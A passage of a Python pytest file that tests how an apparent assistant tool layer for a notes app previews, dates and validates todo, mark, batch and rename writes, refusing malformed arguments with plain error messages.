    card = _preview("batch", {"commands": [mark, _delete(_B), mark]}, blocks)
    assert [op.warnings for op in card.ops] == [[], [], [
        "if an earlier write here deletes this block, or the one it was to "
        "be created under, nothing is marked and the text is added to "
        "today's daily note instead"]]
    assert _becomes(card.ops[2]) == "{{DONE}} a"


@pytest.mark.parametrize("spec", [_A, "{{x}}"])
def test_a_mark_of_a_block_the_batch_deleted_says_it_marks_nothing(spec):
    blocks = {_A: StoredBlock(_INBOX, "a", 0, subtree_hash=_SUB)}
    made = _cmd("create", page="P", text="x", **{"as": "x"})
    card, allowed = _pinned("batch", {"commands": [
        made, _delete(spec), _cmd("mark", uid=spec, mark="DOING")]}, blocks)
    op = card.ops[2]
    assert op.warnings == [
        "write 2 deletes this block first, so nothing is marked and the "
        "text, with this change, is added to today's daily note instead"]
    assert op.content == []
    # that text is dated too
    assert dict(op.targets)["due"] == "2026-12-23"
    commands = allowed["commands"]
    assert isinstance(commands, list)
    assert commands[2]["params"]["due"] == "2026-12-23"


@pytest.mark.parametrize(("args", "due"), [
    ({}, "2026-12-23"), ({"due": None}, "2026-12-23"),
    ({"due": "TOMORROW"}, "2026-12-24"), ({"due": "none"}, "none")])
def test_a_new_todo_shows_and_runs_its_date(args, due):
    text = "milk\n  the blue one\n## Eggs"
    card, allowed = _pinned("save_note", {"text": text, "todo": True, **args})
    assert card.ops[0].targets == [("page", "TODO"), ("parent", None),
                                   ("todo", True), ("due", due),
                                   ("topic", None)]
    assert card.ops[0].content == [("text", text, len(text))]
    assert allowed == {"text": text, "page": "TODO", "todo": True,
                       "due": due}

    card, allowed = _pinned("batch", {"commands": [
        _cmd("todo", page="P", text="milk", **args)]})
    assert card.ops[0].targets[-2:] == [("due", due), ("topic", None)]
    assert card.ops[0].content == [("text", "milk", 4)]
    assert allowed == {"commands": [
        _cmd("todo", page="P", text="milk", due=due)]}


def test_a_note_that_is_no_todo_gets_no_date():
    raw = {"text": "{{TODO}} milk", "page": "P"}
    card, allowed = _pinned("save_note", raw)
    assert dict(card.ops[0].targets)["due"] is None
    assert allowed == raw


@pytest.mark.parametrize(("args", "due", "text"), [
    ({}, None, "{{TODO | due: 2026-12-23}} milk\n  {{DONE}} a child\n"
               "## {{TODO | due: 2026-12-20}} Eggs\n> {{TODO}} said"),
    ({"due": "tomorrow"}, "2026-12-24",
     "{{TODO | due: 2026-12-24}} milk\n  {{DONE}} a child\n"
     "## {{TODO | due: 2026-12-24}} Eggs\n> {{TODO | due: 2026-12-24}} said"),
    ({"due": "none"}, "none", "{{TODO}} milk\n  {{DONE}} a child\n"
                              "## {{TODO}} Eggs\n> {{TODO}} said"),
])
def test_items_that_are_todos_already_show_as_they_are_stored(
        args, due, text):
    # one `due` cannot date the plain item and leave the others their own
    sent = ("milk\n\n\t{{DONE}} a child\n"
            "## {{DONE | due: 2026-12-20}} Eggs\n> {{WAITING}} said")
    card, allowed = _pinned("save_note", {"text": sent, "todo": True, **args})
    assert dict(card.ops[0].targets)["due"] == due
    assert card.ops[0].content == [("text", text, len(text))]
    assert allowed == {"text": text, "page": "TODO", "todo": True,
                       **({} if due is None else {"due": due})}


def test_a_batch_todo_that_is_a_todo_already_shows_as_it_is_stored():
    card, allowed = _pinned("batch", {"commands": [
        _cmd("todo", page="P", text="# {{DONE | due: 2026-12-20}} Eggs")]})
    stored = "# {{TODO | due: 2026-12-20}} Eggs"
    assert dict(card.ops[0].targets)["due"] is None
    assert card.ops[0].content == [("text", stored, len(stored))]
    assert allowed == {"commands": [_cmd("todo", page="P", text=stored)]}


def test_a_batch_todo_of_several_lines_is_one_block():
    sent = "{{DONE}} milk\n  the blue one\u2028or red"
    _, allowed = _pinned("batch", {"commands": [
        _cmd("todo", page="P", text=sent, topic="Work")]})
    stored = "{{TODO | topic: Work}} milk\n  the blue one\u2028or red"
    assert allowed == {"commands": [
        _cmd("todo", page="P", text=stored, topic="Work")]}


def test_string_encoded_marks_run_with_their_dates():
    raw = {"commands": json.dumps([_cmd("mark", uid=_A, due="friday")])}
    _, allowed = _pinned("batch", raw, {_A: StoredBlock(_INBOX, "a")})
    assert allowed == {"commands": [_cmd("mark", uid=_A, due="2026-12-25")]}


_WORDS = ("use YYYY-MM-DD, today, tomorrow, a weekday name or none, or "
          "leave due out if you are not giving a date")


@pytest.mark.parametrize("word", ["someday", "", "2026-02-30", "friday "])
@pytest.mark.parametrize(("short", "where", "make"), [
    ("save_note", "save_note: due: ",
     lambda w: {"text": "t", "todo": True, "due": w}),
    ("update_block", "update_block: due: ", lambda w: {"uid": _A, "due": w}),
    ("batch", "batch item 0: params.due: ", lambda w: {"commands": [
        _cmd("todo", page="P", text="t", due=w)]}),
    ("batch", "batch item 0: params.due: ", lambda w: {"commands": [
        _cmd("mark", uid=_A, due=w)]}),
])
def test_a_bad_date_word_is_refused_naming_the_words(short, where, make,
                                                     word):
    out = check_write(short, make(word), _TODAY)
    assert out == Refusal(
        f"{where}{json.dumps(word)} is not a date: {_WORDS}")


@pytest.mark.parametrize("due", [5, True, ["friday"], {"on": "friday"}])
@pytest.mark.parametrize(("short", "where", "make"), [
    ("save_note", "save_note: due: ",
     lambda d: {"text": "t", "todo": True, "due": d}),
    ("update_block", "update_block: due: ", lambda d: {"uid": _A, "due": d}),
    ("batch", "batch item 0: params.due: ", lambda d: {"commands": [
        _cmd("mark", uid=_A, due=d)]}),
])
def test_a_due_of_another_type_is_refused(short, where, make, due):
    out = check_write(short, make(due), _TODAY)
    # a batch command's params have their own models
    why = ("Input should be a valid string" if short == "batch"
           else "send this as a quoted string, or leave it out")
    assert out == Refusal(f"{where}{why}")


@pytest.mark.parametrize(("short", "raw", "message"), [
    ("save_note", {"text": "t", "due": "friday"},
     "save_note: due needs todo: only a todo has a due date"),
    ("save_note", {"text": "t", "topic": "Work"},
     "save_note: topic needs todo: only a todo has a topic"),
    ("update_block", {"uid": _A}, "update_block: provide exactly one of "
     "text, or a todo change (any of mark, due and topic)"),
    ("update_block", {"uid": _A, "text": "t", "mark": "DONE"},
     "update_block: provide exactly one of text, or a todo change (any of "
     "mark, due and topic)"),
    ("update_block", {"uid": _A, "text": "t", "due": "none"},
     "update_block: provide exactly one of text, or a todo change (any of "
     "mark, due and topic)"),
    ("update_block", {"uid": _A, "text": "t", "topic": "none"},
     "update_block: provide exactly one of text, or a todo change (any of "
     "mark, due and topic)"),
])
def test_todo_arguments_the_tool_would_refuse_make_no_card(
        monkeypatch, short, raw, message):
    monkeypatch.setattr(mcp_tools, "_client", lambda: None)
    assert check_write(short, raw, _TODAY) == Refusal(message)
    # in the tool's own words, before it sends anything
    with pytest.raises(ValueError) as caught:
        run_tool(short, raw)
    assert f"{short}: {caught.value}" == message


@pytest.mark.parametrize("short", ["update_block", "batch"])
def test_a_marked_text_too_long_to_show_is_refused(short):
    blocks = {_A: StoredBlock(_INBOX, "x" * CONTENT_LIMIT_CHARS)}
    raw: dict[str, object] = {"uid": _A, "mark": "DONE"}
    if short == "batch":
        raw = {"commands": [_cmd("mark", uid=_A, mark="DONE")] * 3}
    where = "batch item 0" if short == "batch" else short
    assert _refusal(short, raw, blocks).message == (
        f"{where}: the block's new text is 50009 characters, more than the "
        "card can show, so the assistant cannot mark it")


_JSON_LOOKING = ['{"a": 1}', '[1, "two"]', "null"]


@pytest.mark.parametrize("text", _JSON_LOOKING)
def test_json_looking_block_text_passes_the_gate_as_written(text):
    card, allowed = _pinned("update_block", {"uid": _A, "text": text}, _HELD)
    assert card.ops[0].content == [("text", text, len(text))]
    assert allowed["text"] == text


@pytest.mark.parametrize("sent", _JSON_LOOKING)
def test_json_looking_note_arguments_reach_the_card_as_written(sent):
    # no page title can hold "["
    page = "AI" if sent.startswith("[") else sent
    card, allowed = _pinned("save_note", {
        "text": sent, "page": page, "todo": True, "topic": sent})
    assert dict(card.ops[0].targets)["page"] == page
    assert dict(card.ops[0].targets)["topic"] == topic_value(sent)
    assert allowed["page"] == page


@pytest.mark.parametrize("value", [7, {"a": 1}, ["x"], True])
def test_a_non_string_optional_argument_is_refused_in_plain_words(value):
    r = _refusal("update_block", {"uid": _A, "text": value})
    assert r.message == (
        "update_block: text: send this as a quoted string, or leave it out")


@pytest.mark.parametrize(
    "uid", [malformed_uid(sent) for sent in _JSON_LOOKING + ["[1]"]])
def test_a_json_looking_uid_reaches_the_card_as_written(uid: BlockUid):
    checked = _checked("update_block", {"uid": uid, "text": "t"})
    assert checked.ops[0][1]["uid"] == uid


@pytest.mark.parametrize(
    "title", [raw_title_of(sent) for sent in _JSON_LOOKING + ["[1]"]])
@pytest.mark.parametrize("key", ["title", "new_title"])
def test_a_json_looking_title_reaches_the_card_as_written(
        key: str, title: RawTitle):
    args = {"title": "Inbox", "new_title": "Projects", key: title}
    card, allowed = _pinned("rename_page", args)
    assert dict(card.ops[0].targets)[key] == title
    assert allowed[key] == title


@pytest.mark.parametrize("value", [7, None, {"a": 1}])
@pytest.mark.parametrize(("short", "args", "key"), [
    ("update_block", {"text": "t"}, "uid"),
    ("rename_page", {"new_title": "Projects"}, "title"),
    ("rename_page", {"title": "Inbox"}, "new_title"),
])
def test_a_non_string_title_or_uid_is_refused_in_plain_words(
        short, args, key, value):
    r = _refusal(short, {**args, key: value})
    assert r.message == f"{short}: {key}: send this as a quoted string"
